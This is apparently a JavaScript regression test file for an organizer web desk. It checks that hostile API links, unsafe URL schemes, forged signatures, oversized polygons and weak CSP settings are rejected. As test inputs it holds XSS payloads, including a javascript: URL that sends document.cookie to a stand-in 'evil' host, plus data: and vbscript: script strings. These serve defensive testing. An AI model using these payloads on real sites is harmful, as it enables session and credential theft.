/**
 * BUGHUNT-4 regression tests: the organizer desk (browser side).
 *
 * These cover what a hostile or compromised API can do to the desk, plus the two "the desk
 * believed the server" labels. Pure modules only (no DOM); the page-level guarantees are checked
 * against index.html directly.
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';

import {
  MAX_PROJECTION_POINTS,
  inspectSignedFrame,
  mapProjection,
  mapReport,
  resolveApiBase,
  safeExternalUrl,
  signatureStateOf,
} from './domain.js';
import { SIGNATURE_STATE_LABELS } from './domain.js';
import { createOrgApi } from './api.js';

const NOW = 1_797_100_000_000;

test('BUGHUNT-4: a crafted ?api= link cannot send a staff password to another origin', async () => {
  const page = 'https://desk.example';
  const hostile = resolveApiBase({ search: '?api=https://collect.example', origin: page });
  assert.equal(hostile.baseUrl, page);
  assert.equal(hostile.rejected, 'https://collect.example');
  assert.equal(hostile.reason, 'origin_not_allowlisted');

  // The desk builds its client from baseUrl, so the rejected value never becomes a request target.
  const seen = [];
  const api = createOrgApi({
    baseUrl: hostile.baseUrl,
    fetchImpl: async (url) => {
      seen.push(String(url));
      return { ok: true, status: 200, text: async () => JSON.stringify({ token: 'a'.repeat(64), role: 'organizer', expires_ts: 1 }) };
    },
  });
  await api.login({ user: 'op1', password: 'correct-horse-battery' });
  assert.equal(seen.length, 1);
  assert.equal(seen[0].startsWith('https://desk.example/org/v1/'), true, `stayed on the page origin: ${seen[0]}`);
  assert.equal(JSON.stringify(seen).includes('collect.example'), false);

  // A deployment that really runs the API elsewhere declares it, and only then is it honoured.
  const declared = resolveApiBase({ search: '?api=https://api.example', origin: page, allowOrigins: ['https://api.example'] });
  assert.equal(declared.baseUrl, 'https://api.example');
  assert.equal(declared.source, 'query-allowlisted');

  // Same-origin path prefix (an nginx proxy) needs no allowlist.
  const proxied = resolveApiBase({ search: '?api=/internal', origin: page });
  assert.equal(proxied.baseUrl, page);
  assert.equal(proxied.source, 'query-path');
});

test('BUGHUNT-4: only http(s) and relative URLs reach an href', () => {
  assert.equal(safeExternalUrl('https://photos.example/a.jpg'), 'https://photos.example/a.jpg');
  assert.equal(safeExternalUrl('http://photos.example/a.jpg'), 'http://photos.example/a.jpg');
  assert.equal(safeExternalUrl('/photos/a.jpg'), '/photos/a.jpg');
  assert.equal(safeExternalUrl('./a.jpg'), './a.jpg');
  assert.equal(safeExternalUrl('javascript:fetch("//evil/"+document.cookie)'), null);
  assert.equal(safeExternalUrl('JavaScript:alert(1)'), null);
  assert.equal(safeExternalUrl('data:text/html,<script>alert(1)</script>'), null);
  assert.equal(safeExternalUrl('vbscript:msgbox(1)'), null);
  assert.equal(safeExternalUrl('//evil.example/a.jpg'), null);
  assert.equal(safeExternalUrl('a.jpg'), null);
  assert.equal(safeExternalUrl(null), null);
  assert.equal(safeExternalUrl(42), null);

  // The desk's own mapper drops the link, so the detail panel renders no anchor at all.
  const report = mapReport({ id: 'a'.repeat(16), category: 1, status: 'active', yes: 1, no: 0, photo_url: 'javascript:alert(1)' }, NOW);
  assert.equal(report.photoUrl, null);
  const good = mapReport({ id: 'b'.repeat(16), category: 1, status: 'active', yes: 1, no: 0, photo_url: 'https://photos.example/a.jpg' }, NOW);
  assert.equal(good.photoUrl, 'https://photos.example/a.jpg');
});

test('BUGHUNT-4: a frame with a garbage signature is never labelled "Signed"', () => {
  // A structurally perfect BCAST whose 64 signature bytes are all zero.
  const header = Buffer.alloc(38);
  header[0] = 0x01;
  header[1] = 0x03;
  header[4] = 2;
  Buffer.from('11223344556677aa', 'hex').copy(header, 20);
  Buffer.from('ffffffffffffffff', 'hex').copy(header, 28);
  header.writeUInt32BE(Math.floor(NOW / 1000), 14);
  header.writeUInt16BE(600, 18);
  header.writeUInt16BE(3, 36);
  const forged = Buffer.concat([header, Buffer.from([1, 1, 0x41]), Buffer.alloc(64, 0x00)]).toString('hex');

  const inspected = inspectSignedFrame(forged);
  assert.equal(inspected.state, 'structure_ok');
  assert.equal(signatureStateOf(inspected), 'structure_only');
  assert.equal(SIGNATURE_STATE_LABELS.structure_only, 'Structure OK, signature not verified');
  assert.notEqual(signatureStateOf(inspected), 'signed');
  // Only the server's verification claim earns the word.
  assert.equal(signatureStateOf(inspected, null, true), 'signed');
  assert.equal(signatureStateOf(inspectSignedFrame('00ff')), 'malformed');
});

test('BUGHUNT-4: a huge server-supplied polygon cannot take the desk down', () => {
  const ring = Array.from({ length: 200_000 }, (_, i) => [28.6 + i * 1e-9, 43.9]);
  const projection = mapProjection([{ geometry: { type: 'Polygon', coordinates: [ring] } }], {});
  assert.equal(projection.hasBounds, true);
  assert.ok(Number.isFinite(projection.bbox.minLon));
  assert.ok(Number.isFinite(projection.bbox.maxLat));
  const [x, y] = projection.project([28.64, 43.96]);
  assert.ok(Number.isFinite(x) && Number.isFinite(y));
  // The cap is real, and an empty map still answers with a centred projector.
  assert.equal(MAX_PROJECTION_POINTS, 200_000);
  assert.equal(mapProjection([], {}).hasBounds, false);
});

test('BUGHUNT-4: the desk page carries a strict CSP, no-referrer and no inline-script allowance', () => {
  const html = fs.readFileSync(new URL('./index.html', import.meta.url), 'utf8');
  const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(html);
  assert.ok(csp, 'index.html declares a Content-Security-Policy');
  const policy = csp[1];
  assert.match(policy, /default-src 'none'/);
  assert.match(policy, /script-src 'self'(;|$)/, "script-src is 'self' and nothing else (no unsafe-inline / unsafe-eval)");
  assert.equal(/unsafe-eval/.test(policy), false);
  assert.match(policy, /connect-src 'self'/);
  assert.match(html, /<meta name="referrer" content="no-referrer">/);
  assert.match(html, /<meta name="linkup-api-origins"/, 'the ?api= allowlist is declared in the page');
  assert.equal(/<script(?![^>]*src=)/.test(html), false, 'no inline <script> block for a CSP to have to allow');
});
